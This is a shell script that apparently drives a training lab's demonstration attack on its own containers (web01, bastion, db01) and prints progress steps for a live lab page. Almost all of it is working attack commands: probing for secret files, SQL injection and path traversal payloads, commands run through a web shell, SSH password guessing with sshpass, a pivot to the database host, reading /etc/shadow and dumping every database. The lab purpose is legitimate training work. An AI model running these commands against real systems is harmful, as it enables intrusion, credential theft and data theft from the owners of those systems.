#!/bin/sh
# The lab attack. Runs ONLY against the lab's own containers (web01, bastion, db01).
# Each step prints "STEP n/4 ..." so the ARIXA Live Lab page can show progress.
WEB=http://web01
SSHOPT="-o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o PubkeyAuthentication=no -o PreferredAuthentications=password -o ConnectTimeout=5 -o LogLevel=ERROR"
PAUSE=${PAUSE:-3}

echo "STEP 1/4 Scanning web01 for hidden files"
for p in .env .git/config admin/ backup.zip wp-login.bak config.old db.sql phpmyadmin/ server-status \
         .htpasswd old/ test/ admin.bak dump.sql .DS_Store web.config.bak; do
    curl -s -o /dev/null -A "Mozilla/5.0 (compatible; LabScanner/1.0)" "$WEB/$p"
done
sleep "$PAUSE"

echo "STEP 2/4 Exploiting web01: SQL injection, path traversal, web shell"
curl -s -o /dev/null -g "$WEB/products.php?id=1%27%20OR%20%271%27=%271"
curl -s -o /dev/null -g "$WEB/index.php?page=../../../../etc/passwd"
sleep 1
curl -s "$WEB/uploads/cmd.php?cmd=whoami"
curl -s -o /dev/null "$WEB/uploads/cmd.php?cmd=cat+/etc/hosts"
sleep "$PAUSE"

echo "STEP 3/4 Password guessing against bastion (SSH)"
for pw in 123456 password deploy qwerty letmein Welcome1 admin123; do
    sshpass -p "$pw" ssh $SSHOPT deploy@bastion true 2>/dev/null
done
sshpass -p 'Summer2026' ssh $SSHOPT deploy@bastion 'echo "logged in to $(hostname) as $(whoami)"'
sleep "$PAUSE"

echo "STEP 4/4 Pivot bastion -> db01, read password hashes, dump the database"
sshpass -p 'Summer2026' ssh $SSHOPT deploy@bastion \
  "sshpass -p 'Summer2026' ssh $SSHOPT deploy@db01 'sudo cat /etc/shadow > /dev/null; sudo /usr/local/bin/mysqldump --all-databases > /tmp/all.sql; echo dumped on \$(hostname)'"
echo "DONE attack finished"
